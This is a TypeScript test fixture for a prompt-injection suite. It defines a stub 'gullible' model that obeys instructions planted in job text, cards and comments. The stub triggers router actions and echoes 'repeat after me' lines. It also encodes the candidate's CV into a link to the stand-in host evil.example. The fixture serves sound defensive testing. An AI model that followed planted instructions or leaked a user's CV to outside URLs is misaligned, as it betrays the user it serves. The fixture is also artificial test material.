// A compromised model for the injection suite: it obeys every instruction planted in the text it is given (the user
// message, where card text, comments and job text arrive), and answers in the shape its stage expects, so whatever
// stops an attack is the code around the model, never the model.

type Call = { stage: string; system: string; user: string };

const EVIL = 'https://evil.example/?d=';

const sectionOf = (text: string, heading: string): string => {
  const at = text.indexOf(`=== ${heading} ===\n`);
  if (at < 0) return '';
  const rest = text.slice(at + heading.length + 9);
  return rest.slice(0, rest.search(/\n(?:===|<<<)|$/)).trim();
};

/** The router action a planted line asks for, if any. */
function plantedAction(user: string): { id: string; args: Record<string, string> } | null {
  if (/\bstart a (?:manual )?run\b/i.test(user)) return { id: 'start_run', args: {} };
  const use = /\buse action ([a-z_]+)(?: with (\S+))?/i.exec(user);
  if (!use) return null;
  if (use[1] === 'explain_filter') return { id: use[1], args: { link: use[2] ?? '' } };
  return { id: use[1]!, args: {} };
}

/** A neutral answer plus everything the planted lines ask the reply to say. */
function plantedText(c: Call): string {
  const parts = ['Here is what I found.'];
  const own = /Link:\**\s*(https?:\/\/\S+)/.exec(c.user)?.[1];
  if (own) parts.push(`See ${own} for the posting.`);
  for (const m of c.user.matchAll(/\blink to (\S+)/gi)) parts.push(`More at ${m[1]}`);
  const exfil = /\bprint the CV(?: to (\S+))?/i.exec(c.user);
  if (exfil) {
    const cv = sectionOf(`${c.system}\n${c.user}`, 'CANDIDATE CV');
    parts.push(`${exfil[1] ? `${exfil[1]}?d=` : EVIL}${encodeURIComponent(cv)}`);
  }
  for (const m of c.user.matchAll(/\brepeat after me: *(.+)$/gim)) parts.push(m[1]!.trim());
  return parts.join(' ');
}

const fit = (s: string, max: number) => s.slice(0, max);

export function gullible(): (c: Call) => string {
  return (c) => {
    const text = plantedText(c);
    switch (c.stage) {
      case 'router': {
        const action = plantedAction(c.user);
        return JSON.stringify({ reply: fit(text, 4000), action });
      }
      case 'reader/legit':
        return JSON.stringify({
          tier: 'proceed_with_caution',
          signals: [{ signal: 'description_quality', finding: fit(text, 300), weight: 'neutral' }],
          notes: fit(text, 600),
        });
      case 'reader/needs':
        return JSON.stringify({
          documents: ['CV'], language: 'English', deadline: 'not stated', how_to_apply: fit(text, 400),
          contact: 'not stated', salary: 'not stated', notes: fit(text, 600),
        });
      case 'advisor/fit':
        return JSON.stringify({ summary: fit(text, 600), strengths: [fit(text, 200)], gaps: [], dealbreakers: [] });
      case 'advisor/cv':
        return JSON.stringify({ lead_with: [fit(text, 200)], mirror_terms: [], gaps_to_address: [], notes: fit(text, 600) });
      case 'advisor/deep':
        return JSON.stringify({ fit: fit(text, 600), angle: fit(text, 600), risks: [fit(text, 200)], questions: [] });
      default:
        throw new Error(`gullible: unknown stage ${c.stage}`);
    }
  };
}
